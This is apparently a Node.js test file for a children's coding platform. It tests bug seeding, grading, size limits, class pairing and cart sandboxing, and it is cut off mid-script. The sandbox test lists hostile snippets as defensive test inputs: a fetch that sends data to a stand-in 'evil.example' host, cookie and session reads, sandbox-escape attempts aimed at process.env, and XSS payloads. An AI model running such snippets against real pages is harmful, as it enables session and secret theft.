#!/usr/bin/env node
/**
 * Week 8 (module launch) and the end-of-term showcase, without a browser.
 * docs/plans/gr4-9-term1-plan.md §4 W8, §4.10–4.11, §6, §8.3, §10;
 * term1-2027-plan.md §(f2).
 *
 *  · Bugs: the Gremlin and Fix it seed the grade's bugs into the child's
 *    own cart (Gr 4 a swapped or missing block, Gr 5 + a loop count off by
 *    one, Gr 6 + a wrong comparison or a missing collision; Gr 7 x -= 1 or a
 *    misspelled variable, Gr 8 + an off-by-one loop and a wrong comparison,
 *    Gr 9 two bugs that interact). The cart's own program passes, every
 *    bug makes a test fail, and the fix the child makes passes again.
 *  · Grading and ramp: eight lamps, one per week, at the child's grade
 *    (Gr 8–9 lamp 8 is Safe Launch), trail lamps step up one dial per grade,
 *    every lamp kind judges right and wrong answers, the exercise flow and
 *    the mastery star rule.
 *  · Sandbox isolation: a classmate's hostile cart code (ThinkaSandbox,
 *    JS-Interpreter) cannot touch the DOM, storage, the network, the page's
 *    globals or prototypes, and a loop that never stops is caught.
 *  · Sizes: the snapshot ladder keeps the picture ≤ 12 KB, ThinkaCart keeps
 *    the cart ≤ 40 KB, a Grades 1–3 showcase piece stays ≤ 16 KB.
 *  · Play-Swap pairing (the real build/class_store.py): nobody gets their
 *    own cart, every cart is played, Grades 1–3 get an easy cart, Swap and
 *    Next round never land on their own, reviews of your own cart are
 *    refused, the term report freezes the picture but never the code.
 *  · Report showcase copy: no acronyms or abbreviations, the first name and
 *    never a pronoun, ≤ 30 words a sentence, ≤ 120 words of notes a page,
 *    "extra-curricular", never "after-school".
 * Run: node build/test_launch.js
 */
'use strict';

const assert = require('assert');
const {spawnSync} = require('child_process');
const fs = require('fs');
const path = require('path');
const vm = require('vm');

const ROOT = path.join(__dirname, '..');
let passed = 0;

function test(name, fn) {
  fn();
  passed++;
  console.log('ok  ' + name);
}

function read(rel) {
  return fs.readFileSync(path.join(ROOT, rel), 'utf8');
}

/** A realm like the lesson page: the banks, the solver, JS-Interpreter, the sandbox and the cart player. */
function realm(extra) {
  const store = {};
  const box = Object.assign({
    console,
    localStorage: {
      getItem(k) { return Object.prototype.hasOwnProperty.call(store, k) ? store[k] : null; },
      setItem(k, v) { store[k] = String(v); },
      removeItem(k) { delete store[k]; },
    },
  }, extra || {});
  box.window = box;
  vm.createContext(box);
  ['appengine/common/thinka_solver.js', 'appengine/common/thinka_metrics.js', 'appengine/common/thinka_cart.js', 'appengine/lessons/precision-bank.js',
    'appengine/lessons/keyline-bank.js', 'appengine/lessons/rush-bank.js', 'appengine/lessons/route-bank.js', 'appengine/lessons/planner-bank.js',
    'appengine/lessons/tides-bank.js', 'appengine/third-party/JS-Interpreter/compressed.js', 'appengine/common/cart_sandbox.js',
    'appengine/common/cart_player.js', 'appengine/lessons/launch-bank.js', 'appengine/common/showcase_art.js', 'appengine/common/report-copy.js',
    'appengine/lessons/art/launch-art.js', 'appengine/lessons/launch.js'].forEach((rel) => {
    vm.runInContext(read(rel), box, {filename: rel});
  });
  box.__store = store;
  return box;
}

const R = realm();
const L = R.LaunchBank;
const plain = (x) => JSON.parse(JSON.stringify(x));

function cartFor(theme, starter, rules, grade) {
  const tiles = R.RouteBank.starterTiles(starter);
  const c = {grade: grade, title: 'Dune Dash', theme: theme, level: {tiles: tiles}, rules: rules};
  if (grade >= 7) {
    c.code = {kind: 'js', src: R.TidesBank.gameSource(R.TidesBank.cleanTide(rules), {title: 'Dune Dash'})};
  }
  return c;
}

const RULES = [{win: 'collect-all', enemy: 'patrol', points: 10}, {win: 'survive', enemy: 'chase', points: 25, spawn: {everySec: 2, burst: 3}},
  {win: 'reach-goal', enemy: 'bounce', points: 5, twist: {kind: 'wave-pattern', rows: [2, 4, 6]}}];

// ---------------------------------------------------------------------------
// Bugs.

/** Fix an Arcade Crew program the way a child does with the block editor. */
function fixArcade(prog) {
  let rows = plain(prog.rows);
  prog.bugs.slice().reverse().forEach((b) => {
    if (b.kind === 'swap') {
      rows = plain(L.editRows(rows, {op: 'down', row: b.rows[0]}));
    } else if (b.kind === 'offbyone') {
      rows = plain(L.editRows(rows, {op: 'n', row: b.row, n: rows[b.row].n - 1}));
    } else if (b.kind === 'compare') {
      rows = plain(L.editRows(rows, {op: 'cmp', row: b.row, cmp: '='}));
    } else {
      rows = plain(L.editRows(rows, {op: 'insert', row: b.row, block: b.block}));
    }
  });
  return rows;
}

test('Arcade Crew bugs by grade: Gr 4 a swapped or missing block, Gr 5 + an off-by-one loop, Gr 6 + a comparison or collision', () => {
  let n = 0;
  for (const starter of R.RouteBank.STARTERS) {
    RULES.forEach((rules, ri) => {
      for (const g of [4, 5, 6]) {
        for (let seed = 1; seed <= 6; seed++) {
          const c = cartFor(['karoo-dusk', 'fynbos-neon', 'space-veld'][ri], starter.id, rules, g);
          const p = L.seedArcade(c, g, seed, 'fixit');
          const kinds = p.bugs.map((b) => b.kind);
          assert.ok(L.runArcade(p.original, p.meta).ok, 'the cart\'s own program passes');
          assert.strictEqual(L.runArcade(p.rows, p.meta).ok, false, 'the bugged copy fails');
          if (g === 4) {
            assert.strictEqual(kinds.length, 1);
            assert.ok(['missing', 'swap'].indexOf(kinds[0]) !== -1);
          } else if (g === 5) {
            assert.strictEqual(kinds.length, 2);
            assert.ok(['missing', 'swap'].indexOf(kinds[0]) !== -1 && kinds[1] === 'offbyone');
          } else {
            assert.strictEqual(kinds.length, 2);
            assert.ok(kinds[0] === 'offbyone' && ['compare', 'collision'].indexOf(kinds[1]) !== -1);
          }
          const fixed = fixArcade(p);
          const res = L.runArcade(fixed, p.meta);
          assert.ok(res.ok, starter.id + ' gr' + g + ' seed ' + seed + ': the fix passes (' + (res.fail && res.fail.why) + ')');
          // The first failing test names the bug's row, purple on the right block.
          const fail = L.runArcade(p.rows, p.meta).fail;
          assert.ok(fail.row >= 0 && fail.row < p.rows.length && fail.why.length > 10);
          n++;
        }
      }
    });
  }
  assert.strictEqual(n, R.RouteBank.STARTERS.length * RULES.length * 3 * 6);
});

test('the Gremlin (explore) seeds exactly one swapped or missing step in the child\'s own Level 1', () => {
  for (const g of [4, 5, 6]) {
    for (let seed = 1; seed <= 20; seed++) {
      const p = L.seedArcade(cartFor('karoo-dusk', 'switchback', RULES[0], g), g, seed, 'explore');
      assert.strictEqual(p.bugs.length, 1);
      assert.ok(['swap', 'missing'].indexOf(p.bugs[0].kind) !== -1);
      assert.strictEqual(p.meta.ownLevel, true);
      assert.ok(L.runArcade(fixArcade(p), p.meta).ok);
    }
  }
  // A child who missed Week 5 still gets a cart that runs (the starter level).
  const missed = L.seedArcade({title: 'X'}, 5, 3, 'explore');
  assert.strictEqual(missed.meta.ownLevel, false);
  assert.ok(L.runArcade(missed.original, missed.meta).ok);
});

test('Studio Crew bugs by grade: Gr 7 x -= 1 or a misspelled variable, Gr 8 off-by-one + comparison, Gr 9 two that interact', () => {
  for (const g of [7, 8, 9]) {
    RULES.forEach((rules, ri) => {
      for (let seed = 1; seed <= 5; seed++) {
        const c = cartFor('space-veld', 'crossroads', rules, g);
        const p = L.seedStudio(c, g, seed, 'fixit');
        const kinds = p.bugs.map((b) => b.kind);
        assert.strictEqual(p.own, true, 'their own W7 code');
        assert.ok(L.checkStudio(p.ref, p.ref, c, p.seed).ok, 'their working code passes');
        const res = L.checkStudio(p.src, p.ref, c, p.seed);
        assert.strictEqual(res.ok, false);
        if (g === 7) {
          assert.strictEqual(kinds.length, 1);
          assert.ok(['typo', 'minus'].indexOf(kinds[0]) !== -1);
        } else if (g === 8) {
          assert.deepStrictEqual([kinds.length, kinds[0]], [2, 'offbyone']);
          assert.ok(['compare', 'compare2'].indexOf(kinds[1]) !== -1);
        } else {
          assert.deepStrictEqual([kinds.length, kinds[0]], [2, 'offbyone']);
          assert.ok(['typo', 'compare'].indexOf(kinds[1]) !== -1);
          // Two bugs that interact: fixing one is not enough.
          const lines = p.src.split('\n');
          lines[p.bugs[0].line] = p.bugs[0].before;
          assert.strictEqual(L.checkStudio(lines.join('\n'), p.ref, c, p.seed).ok, false, 'half a fix still fails');
          // Gr 9 reads one error line: a crash names a line.
          assert.ok(res.crash && res.line >= 0, 'an error line to read');
        }
        const fixedLines = p.src.split('\n');
        p.bugs.forEach((b) => { fixedLines[b.line] = b.before; });
        assert.ok(L.checkStudio(fixedLines.join('\n'), p.ref, c, p.seed).ok, 'retyping the buggy lines fixes it');
        p.bugs.forEach((b) => assert.ok(/^Line \d+: /.test(L.bugLogLine(b, true))));
        void ri;
      }
    });
  }
});

test('bug log lines are real sentences; empty or one-word logs are refused', () => {
  ['swap', 'missing', 'offbyone', 'compare', 'collision'].forEach((kind) => assert.ok(L.logOk(L.bugLogLine({kind: kind}, false))));
  assert.strictEqual(L.logOk('fixed'), false);
  assert.strictEqual(L.logOk('  '), false);
  assert.strictEqual(L.cleanLog('<b>Line 3</b>\u0000 ok').indexOf('\u0000'), -1);
});

// ---------------------------------------------------------------------------
// Grading and ramp.

test('Tower Run: eight lamps, one per week, at the child\'s grade; Gr 8–9 lamp 8 is Safe Launch', () => {
  const kinds = {
    4: ['choice', 'pixels', 'type', 'type', 'trail', 'plans', 'fold', 'bugsteps'],
    5: ['choice', 'pixels', 'type', 'type', 'trail', 'plans', 'fold', 'bugsteps'],
    6: ['choice', 'pixels', 'type', 'type', 'trail', 'plans', 'fold', 'bugsteps'],
    7: ['choice', 'choice', 'edit', 'type', 'parsons', 'choice', 'choice', 'bugline'],
    8: ['choice', 'choice', 'edit', 'ledger', 'parsons', 'query', 'choice', 'safe'],
    9: ['choice', 'choice', 'edit', 'ledger', 'parsons', 'query', 'choice', 'safe']
  };
  for (const g of [4, 5, 6, 7, 8, 9]) {
    for (let seed = 1; seed <= 40; seed++) {
      const t = L.tower(g, seed, {title: 'Dune Dash'});
      assert.deepStrictEqual(plain(t.map((l) => l.kind)), kinds[g], 'gr' + g + ' seed ' + seed);
      assert.deepStrictEqual(plain(t.map((l) => l.week)), [1, 2, 3, 4, 5, 6, 7, 8]);
      assert.deepStrictEqual(plain(t.map((l) => l.colour)), plain(L.LAMP_WEEKS.map((w) => w.colour)));
    }
  }
  // Seeded: the same child gets the same run; two children at a table differ.
  assert.deepStrictEqual(plain(L.tower(5, 11)), plain(L.tower(5, 11)));
  assert.notDeepStrictEqual(plain(L.tower(5, 11)), plain(L.tower(5, 12)));
});

test('the ramp: each grade steps up one dial (grid, slack, items, hazards, typing floor, Gr 6 nested loops, Gr 9 averages)', () => {
  const trail = {4: [6, 4, 4, 0, 0], 5: [7, 5, 3, 1, 0], 6: [8, 5, 2, 1, 1]};
  for (const g of [4, 5, 6]) {
    for (let seed = 1; seed <= 30; seed++) {
      const t = L.tower(g, seed);
      const tl = t[4];
      const hz = tl.rows.join('').split('^').length - 1;
      const items = tl.rows.join('').split('*').length - 1;
      assert.deepStrictEqual([tl.rows[0].length, tl.rows.length, tl.cap - tl.par, items, hz], trail[g]);
      assert.strictEqual(t[3].floor, {4: 85, 5: 87, 6: 89}[g], 'typing floor');
      assert.strictEqual(t[1].size, {4: 4, 5: 5, 6: 6}[g], 'blueprint size');
      if (g === 6) {
        assert.ok(t[6].nested, 'Gr 6 folds a loop inside a loop');
      }
      assert.strictEqual(t[5].plans.length, g === 4 ? 2 : 3, 'Gr 5–6 add a shorter plan that stops early');
    }
  }
  assert.ok(L.tower(9, 3)[3].answers[0].indexOf('AVERAGE') !== -1 && L.tower(8, 3)[3].answers[0].indexOf('SUM') !== -1);
  assert.ok(/OR/.test(L.tower(9, 3)[5].task) && /AND/.test(L.tower(8, 3)[5].task));
});

test('every lamp kind judges right and wrong answers', () => {
  for (const g of [4, 5, 6, 7, 8, 9]) {
    for (let seed = 1; seed <= 25; seed++) {
      L.tower(g, seed, {title: 'Dune Dash'}).forEach((lamp) => {
        let right;
        let wrong;
        switch (lamp.kind) {
          case 'choice': right = lamp.answer; wrong = lamp.opts.find((o) => o !== lamp.answer); break;
          case 'query': right = lamp.answer; wrong = String(Number(lamp.answer) + 1); break;
          case 'pixels': right = lamp.target.slice(); wrong = lamp.target.map((v, i) => (i === 0 ? !v : v)); break;
          case 'type': right = lamp.target; wrong = 'zzzz'; break;
          case 'edit': right = lamp.target; wrong = lamp.from; break;
          case 'ledger': right = lamp.answers[0]; wrong = 'SUM(B2:B4)'; break;
          case 'trail': right = lamp.route; wrong = lamp.route.slice(0, 1); break;
          case 'parsons': right = lamp.lines.map((_, i) => i); wrong = right.slice().reverse(); break;
          case 'plans': right = 'short'; wrong = 'long'; break;
          case 'fold': case 'bugline': case 'bugsteps': right = lamp.answer; wrong = lamp.answer + 1; break;
          case 'safe': return;
          default: throw new Error('unknown lamp ' + lamp.kind);
        }
        assert.ok(L.lampCheck(lamp, right).ok, lamp.kind + ' right answer, gr' + g + ' seed ' + seed);
        const w = L.lampCheck(lamp, wrong);
        assert.strictEqual(w.ok, false, lamp.kind + ' wrong answer passes');
        assert.ok(typeof w.why === 'string' && w.why.length > 3, lamp.kind + ' explains in purple');
        assert.ok(L.lampScore(lamp, true, 5) > L.lampScore(lamp, false, 5), 'first try scores more');
      });
    }
  }
});

test('mastery stars: 3 for ≤1 wrong and ≤1 hint, 2 for ≤4 wrong, else 1 (score never buys stars)', () => {
  assert.strictEqual(R.ThinkaMetrics.explainerStars(1, 1), 3);
  assert.strictEqual(R.ThinkaMetrics.explainerStars(2, 0), 2);
  assert.strictEqual(R.ThinkaMetrics.explainerStars(4, 3), 2);
  assert.strictEqual(R.ThinkaMetrics.explainerStars(5, 0), 1);
});

test('the module: the Gremlin explore, then Tower → (Safe Launch) → Fix it → Launch, with no Next button', () => {
  const M = R.ThinkaModules.launch;
  for (const g of [4, 5, 6, 7, 8, 9]) {
    assert.deepStrictEqual(plain(M.scenes('', g).map((s) => s.id)), ['gremlin']);
    assert.deepStrictEqual(plain(M.exercise('', g).map((s) => s.id)), g >= 8 ? ['tower', 'safe', 'fixit', 'launch'] : ['tower', 'fixit', 'launch']);
  }
  assert.strictEqual(typeof M.overtime, 'function');
  assert.strictEqual(R.ThinkaLaunch.crew(6), 'Arcade Crew');
  assert.strictEqual(R.ThinkaLaunch.crew(7), 'Studio Crew');
  const src = read('appengine/lessons/launch.js');
  assert.doesNotMatch(src, /xpNext|ctx\.done\(\)/, 'no Next button, no tap-through');
  assert.doesNotMatch(src, /speechSynthesis|SpeechSynthesis/, 'no voice-over');
  assert.doesNotMatch(src + read('appengine/lessons/launch.css'), /#D93F4C|--brick\b|brick-tint/i, 'mistakes are purple, never red');
});

test('Safe Launch: phish or legit with a clue, the launch checklist, and a passphrase that is never stored', () => {
  for (const g of [8, 9]) {
    for (let seed = 1; seed <= 20; seed++) {
      const mails = L.inbox(g, seed, 'Comet Run');
      assert.strictEqual(mails.length, 4);
      assert.strictEqual(mails.filter((m) => m.kind === 'phish').length, 2);
      mails.forEach((m) => {
        assert.ok(L.inboxCheck(m, m.kind, m.clues[0]).ok);
        assert.strictEqual(L.inboxCheck(m, m.kind === 'phish' ? 'legit' : 'phish', '').ok, false);
        if (m.kind === 'phish') {
          const bad = L.CLUES.map((c) => c.id).find((c) => m.clues.indexOf(c) === -1);
          assert.strictEqual(L.inboxCheck(m, 'phish', bad).ok, false, 'the clue matters');
        }
      });
      const ck = L.checklist({title: 'Comet Run', sprites: {hero: {from: 'own'}, enemy: {from: 'preset:jackal'}}}, g, seed, 'Sipho');
      assert.ok(ck.notes.some((n) => n.personal) && ck.notes.some((n) => !n.personal));
      assert.deepStrictEqual(plain(ck.credits.map((c) => c.slot)), ['enemy', 'collectible'], 'credit what you did not draw');
      assert.strictEqual(ck.footprint, g >= 9);
    }
  }
  assert.strictEqual(L.passphrase('comet123', ['Sipho']).ok, false);
  assert.strictEqual(L.passphrase('sipho rides the comet', ['Sipho']).ok, false, 'no name');
  assert.ok(L.passphrase('purple kettle river dance', ['Sipho', 'Comet Run']).ok);
  assert.doesNotMatch(read('appengine/lessons/launch.js'), /(writeJson|setItem|patch)\([^)]*lnPass/, 'the passphrase is never written anywhere');
});

// ---------------------------------------------------------------------------
// Sandbox isolation.

test('a hostile cart cannot touch the DOM, storage, the network or the page\'s globals', () => {
  const spy = {storage: 0, fetch: 0, xhr: 0, dom: 0};
  const host = realm({
    document: {get body() { spy.dom++; return {}; }, createElement() { spy.dom++; return {}; }, cookie: 'secret=1'},
    fetch() { spy.fetch++; },
    XMLHttpRequest: function() { spy.xhr++; },
    process: {env: {SECRET: 'x'}},
  });
  host.localStorage.setItem = function() { spy.storage++; };
  host.localStorage.getItem = function() { spy.storage++; return 'stolen'; };
  const SB = host.ThinkaSandbox;
  assert.ok(SB.available());
  const hostile = [
    'function TIC() { localStorage.setItem("thinkaCart_t1", "{}"); }',
    'function TIC() { return window.localStorage.getItem("thinkaStudentSession"); }',
    'function TIC() { document.body.innerHTML = "hacked"; }',
    'function TIC() { return document.cookie; }',
    'function TIC() { fetch("http://evil.example/steal?c=1"); }',
    'function TIC() { var x = new XMLHttpRequest(); x.open("GET", "/class/api/backup"); }',
    'function TIC() { return (function(){ return this; })().constructor.constructor("return process")().env; }',
    'function TIC() { return Function("return globalThis.process")(); }',
    'function TIC() { return eval("process.env.SECRET"); }',
    'function TIC() { return typeof require === "function" ? require("fs") : "none"; }',
    'Object.prototype.polluted = "yes"; Array.prototype.evil = 1; window.hacked = 1; this.hacked2 = 1; function TIC() { return [1].evil; }',
    'function TIC() { var s = "x"; for (;;) { s += s; } }',
    'function TIC() { while (true) {} }',
    'function TIC() { return /(a+)+$/.test("aaaaaaaaaaaaaaaaaaaaaaaaaaaa!"); }',
  ];
  hostile.forEach((src) => {
    const m = SB.boot(src, {});
    if (!m.ok) {
      return;
    }
    const res = m.frame();
    if (res.ok && res.value !== undefined && res.value !== null) {
      const v = JSON.stringify(res.value);
      assert.ok(v.indexOf('SECRET') === -1 && v.indexOf('stolen') === -1 && v.indexOf('secret=1') === -1, src + ' leaked ' + v);
      assert.ok(v.length <= 8 * 1024, 'values out of the sandbox are small copies');
    }
  });
  assert.deepStrictEqual(spy, {storage: 0, fetch: 0, xhr: 0, dom: 0}, 'nothing on the page was touched');
  assert.strictEqual(({}).polluted, undefined);
  assert.strictEqual(vm.runInContext('({}).polluted', host), undefined, 'the page realm\'s prototypes are untouched');
  assert.strictEqual(vm.runInContext('typeof hacked + typeof hacked2', host), 'undefinedundefined', 'no new page globals');
  const loop = SB.boot('function TIC() { while (true) {} }', {}).frame();
  assert.strictEqual(loop.ok, false);
  assert.match(loop.why, /loop ran too long/);
  assert.strictEqual(SB.boot('function TIC() { return `x`; }', {}).ok, false, 'template strings are refused, not run');
  assert.strictEqual(SB.boot('x'.repeat(17 * 1024), {}).ok, false, 'over 16 KB of code is refused');
});

test('a classmate\'s console cart plays only through the sandbox (cart player), never eval or new Function', () => {
  const player = read('appengine/common/cart_player.js');
  const sandbox = read('appengine/common/cart_sandbox.js');
  assert.doesNotMatch(player + sandbox, /\beval\(|new Function\(/);
  assert.match(player, /SB\.boot\(f\.code/);
  const f = R.ThinkaCartPlayer.facts({grade: 8, code: {kind: 'js', src: 'let n = 0; function TIC() { n += 1; cls(0); spr(HERO, n, 60); localStorage.clear(); }'}});
  const m = R.ThinkaCartPlayer.consoleMachine(f, {seed: 3});
  assert.strictEqual(m.ok, true);
  const tick = m.tick(-1);
  assert.strictEqual(tick.ok, false, 'reaching for localStorage crashes the cart, not the page');
  assert.match(tick.why, /localStorage is not defined/);
  const good = R.ThinkaCartPlayer.consoleMachine(R.ThinkaCartPlayer.facts(cartFor('space-veld', 'crossroads', RULES[1], 8)), {seed: 3});
  for (let i = 0; i < 120; i++) {
    const t = good.tick(R.TidesBank.padAt(i));
    assert.ok(t.ok, 'their own game runs frame ' + i + ': ' + t.why);
  }
});

// ---------------------------------------------------------------------------
// Sizes: snapshot ≤ 12 KB, cart ≤ 40 KB, Grades 1–3 showcase ≤ 16 KB.

function fakeCanvas(sizes) {
  const tries = [];
  function canvas(w, h) {
    return {
      width: w, height: h,
      getContext() { return {imageSmoothingEnabled: true, drawImage() {}}; },
      toDataURL(type, q) {
        tries.push([w, type, q || 0]);
        const n = sizes(w, type, q);
        const head = 'data:' + type + ';base64,';
        return head + 'A'.repeat(Math.max(0, n - head.length));
      },
      ownerDocument: {createElement() { return canvas(120, 68); }},
    };
  }
  const c = canvas(240, 136);
  c.tries = tries;
  return c;
}

test('Snap: PNG first; over 12 KB it steps down to WebP 0.8, 0.6, then half size, and is always ≤ 12 KB', () => {
  const CP = R.ThinkaCartPlayer;
  const small = CP.snapshot(fakeCanvas(() => 5000));
  assert.deepStrictEqual([small.type, small.w, small.bytes <= 12 * 1024], ['image/png', 240, true]);
  const webp = CP.snapshot(fakeCanvas((w, type, q) => (type === 'image/png' ? 30000 : (q === 0.8 ? 14000 : 9000))));
  assert.deepStrictEqual([webp.type, webp.w], ['image/webp', 240], 'WebP 0.6 when PNG and 0.8 are too big');
  const half = CP.snapshot(fakeCanvas((w) => (w === 240 ? 40000 : 8000)));
  assert.deepStrictEqual([half.w, half.h], [120, 68], 'half size as the last step');
  for (let k = 0; k < 40; k++) {
    const got = CP.snapshot(fakeCanvas((w, type, q) => 2000 + ((k * 7919 + w * 13 + (q || 0) * 1000) % 30000)));
    assert.ok(!got.img || got.img.length <= 12 * 1024, 'never over 12 KB');
  }
  assert.strictEqual(CP.MAX_SNAP, 12 * 1024);
});

test('the cart stays ≤ 40 KB: a full cart with a 12 KB snapshot syncs; anything bigger is refused', () => {
  const C = R.ThinkaCart;
  const s = R.__store;
  Object.keys(s).forEach((k) => delete s[k]);
  C.setTheme('karoo-dusk');
  C.patch('title', 'Dune Dash');
  C.patch('code', {kind: 'js', src: 'x'.repeat(15 * 1024)});
  const grid = new Array(256).fill(0).map((_, i) => i % 5);
  ['hero', 'enemy', 'collectible', 'sidekick'].forEach((slot) => C.setSprite(slot, {w: 16, h: 16, frames: [C.encodeSprite(grid, 16, 16), C.encodeSprite(grid, 16, 16)], from: 'own'}));
  assert.ok(C.setSnapshot('data:image/png;base64,' + 'A'.repeat(12 * 1024 - 120), 240, 136, 8), 'a 12 KB snapshot fits');
  const cart = C.read();
  assert.ok(C.byteSize(cart) <= 40 * 1024, 'cart ' + C.byteSize(cart));
  assert.strictEqual(C.setSnapshot('data:image/png;base64,' + 'A'.repeat(13 * 1024), 240, 136, 8), null, 'a 13 KB snapshot is refused');
  assert.strictEqual(C.patch('story', 'y'.repeat(14 * 1024)), null, 'over 40 KB is refused');
  assert.strictEqual(C.lastError, 'too-big');
  assert.ok(C.read().snapshot.img.length <= 12 * 1024, 'the last good cart is kept');
});

test('Grades 1–3 showcase pieces stay ≤ 16 KB (thumbnail ≤ 6 KB, Turtle path ≤ 8 KB) and draw as SVG', () => {
  const A = R.ThinkaShowcaseArt;
  const thumb = 'data:image/png;base64,' + 'A'.repeat(6 * 1024 - 30);
  const ids = Object.keys(A.LABELS);
  const stamps = (n) => new Array(n).fill(0).map((_, i) => [ids[i % ids.length], 300 - i * 7, 190 - i * 5, 1.9, i % 4]);
  const turtle = {strokes: [], shapes: []};
  for (let i = 0; i < 12; i++) {
    const shape = Object.keys(A.SHAPES)[i % 5];
    turtle.strokes.push({d: A.turtlePath(shape, 12, 70, 40 + i * 20, 100), c: i % 4});
    turtle.shapes.push({shape: shape, times: 12, size: 70});
  }
  const pieces = [
    {kind: 'scene', title: 'My Karoo day', world: 'karoo', data: {stamps: stamps(30)}, thumb: thumb},
    {kind: 'story', title: 'The busy bees', world: 'fynbos', thumb: thumb,
      data: {panels: [0, 1, 2].map((i) => ({world: A.WORLD_IDS[i], stamps: stamps(12), caption: 'The bee flew all the way over the big hill to the flowers!!'}))}},
    {kind: 'turtle', title: 'Stars over the Karoo', world: 'karoo', data: Object.assign({sky: 'night'}, turtle), thumb: thumb},
  ];
  pieces.forEach((p) => {
    const clean = A.clean(p);
    assert.ok(A.byteSize(clean) <= 16 * 1024, p.kind + ' piece ' + A.byteSize(clean) + ' B');
    assert.ok(clean.thumb.length <= 6 * 1024);
    assert.match(A.svg(clean), /^<svg [^>]*viewBox/);
    assert.strictEqual(clean.week, 8);
    if (p.kind === 'turtle') {
      assert.ok(clean.data.strokes.reduce((n, s) => n + s.d.length, 0) <= 8 * 1024, 'pen path ≤ 8 KB');
    }
  });
  // Nothing unsafe survives into the report's SVG.
  const evil = A.clean({kind: 'story', title: '<script>alert(1)</script>', data: {panels: [{world: 'coast', stamps: [['bot', 10, 10, 1, 0], ['<img onerror=x>', 1, 1, 1, 0]],
    caption: '"><script>x</script>'}]}});
  const svg = A.svg(evil);
  assert.doesNotMatch(svg, /<script|onerror/);
  assert.strictEqual(evil.data.panels[0].stamps.length, 1);
  const tz = A.svg(A.clean({kind: 'turtle', data: {strokes: [{d: 'M0 0L10 10" onload="x', c: 0}]}}));
  assert.doesNotMatch(tz, /onload/);
  // Open choices: two children with different choices never get the same picture.
  assert.notStrictEqual(A.svg(A.clean(pieces[0])), A.svg(A.clean(Object.assign({}, pieces[0], {world: 'coast'}))));
  assert.deepStrictEqual(Object.keys(A.WORLDS), ['karoo', 'fynbos', 'coast']);
  A.WORLD_IDS.forEach((w) => assert.strictEqual(A.WORLDS[w].stamps.length, 12, 'twelve props per world (with Thinka Bot)'));
});

test('the Grades 1–3 Week 8 keeps Fix-it Depot and the Signal Tower, then opens the showcase maker with no tap-through', () => {
  const box = realm();
  vm.runInContext(read('appengine/lessons/showcase.js') + '\n' + read('appengine/lessons/debug.js'), box);
  const ids = plain(box.ThinkaModules.debug.exercise('foundation').map((s) => s.id));
  assert.deepStrictEqual(ids, ['tower1', 'tower2', 'tower3', 'tower4', 'tower5', 'tower6', 'tower7', 'tower8', 'towerfinish', 'showcase']);
  assert.deepStrictEqual(plain(box.ThinkaModules.debug.scenes('foundation').map((s) => s.id)), ['spot', 'fix']);
  const debug = read('appengine/lessons/debug.js');
  assert.match(debug, /ThinkaShowcase\.setup\(ctx/);
  assert.match(read('appengine/lessons/load.js'), /debug: \[\s*'common\/showcase_art\.js',\s*'lessons\/showcase\.js',\s*'lessons\/debug\.js'/);
  const sc = read('appengine/lessons/showcase.js');
  assert.match(sc, /grade === 1 \? \['scene'\] : \(grade === 2 \? \['scene', 'story'\] : \['turtle', 'story'\]\)/, 'Gr 1 scene; Gr 2 scene or story; Gr 3 Turtle or story');
});

// ---------------------------------------------------------------------------
// Play-Swap pairing and the class Arcade (the real hub code in Python).

test('Play-Swap pairing: nobody gets their own cart, every cart is played, Grades 1–3 get an easy one (build/class_store.py)', () => {
  const script = `
import json, os, sys, tempfile
sys.path.insert(0, ${JSON.stringify(path.join(ROOT, 'build'))})
import class_store as cs
out = {'checked': 0}
for n in range(0, 12):
  owners = [{'id': 'o%d' % i, 'easy': i % 3 != 0} for i in range(n)]
  minis = [{'id': 'm%d' % i, 'grade': 2, 'offset': 0} for i in range(3)]
  for rnd in range(0, 9):
    for offs in ([0] * n, [i % 4 for i in range(n)]):
      players = [{'id': 'o%d' % i, 'grade': 5, 'offset': offs[i]} for i in range(n)] + minis
      pairs = cs.playswap_pairs(owners, players, rnd)
      for p in players:
        got = pairs[p['id']]
        assert got != p['id'], ('own cart', n, rnd, p)
        if n >= 2 or not p['id'].startswith('o'):
          assert got is not None or n == 0, ('no cart', n, rnd, p)
        if p['id'].startswith('m') and any(o['easy'] for o in owners):
          assert [o for o in owners if o['id'] == got][0]['easy'], ('mini got a hard cart', n, rnd)
      if n >= 2 and len(set(offs)) == 1:
        played = sorted(pairs['o%d' % i] for i in range(n))
        assert played == sorted('o%d' % i for i in range(n)), ('every cart once', n, rnd)
      out['checked'] += 1
# End to end on a store: launch, start, swap, play, review, next, freeze.
tmp = tempfile.mkdtemp()
store = cs.ClassStore(os.path.join(tmp, 'thinka-class.json'))
klass, _ = store.create_class('Depot', 5)
kids = {}
for name, grade in (('Thabo', 5), ('Naledi', 5), ('Zanele', 6), ('Sipho', 8), ('Mpho', 2)):
  st, _ = store.add_student(klass['id'], name, 'T', grade)
  kids[name] = st['id']
tokens = {}
for name, sid in kids.items():
  res = store.sign_in(klass['id'], sid)
  tokens[name] = res['token']
cart = lambda title, code: json.dumps({'v': 2, 'title': title, 'launchedAt': 1772450000, 'theme': 'karoo-dusk',
  'snapshot': {'img': 'data:image/png;base64,AAAA', 'w': 240, 'h': 136}, 'code': {'kind': 'js', 'src': code} if code else None})
for name in ('Thabo', 'Naledi', 'Zanele', 'Sipho'):
  store.put_progress(tokens[name], {'thinkaCart_t1': cart(name + ' Run', 'function TIC(){}' if name == 'Sipho' else '')})
# Play-Swap only exists once 2 or more children launched a game.
solo, _ = store.create_class('Solo', 5)
one, _ = store.add_student(solo['id'], 'Ayo', 'T', 5)
two, _ = store.add_student(solo['id'], 'Bea', 'T', 5)
tok1 = store.sign_in(solo['id'], one['id'])['token']
tok2 = store.sign_in(solo['id'], two['id'])['token']
state, err = store.playswap(solo['id'], 'start')
assert err and not state, 'no launched games: Play-Swap refuses to start'
assert store.today_for_token(tok2)['playswap']['ready'] is False
store.put_progress(tok1, {'thinkaCart_t1': cart('Ayo Run', '')})
state, err = store.playswap(solo['id'], 'start')
assert err and '2 children' in err, 'one launched game: still no Play-Swap'
assert store.list_classes()[[c['id'] for c in store.list_classes()].index(solo['id'])]['launchedGames'] == 1
store.put_progress(tok2, {'thinkaCart_t1': cart('Bea Run', '')})
assert store.today_for_token(tok2)['playswap']['ready'] is True
state, err = store.playswap(solo['id'], 'start')
assert not err and state['on'], 'two launched games: Play-Swap starts'
state, err = store.playswap(klass['id'], 'start')
assert not err and state['on'] and state['carts'] == 4
for name in kids:
  got, err = store.playswap_for_token(tokens[name])
  assert not err and got['ownerId'] != kids[name], name
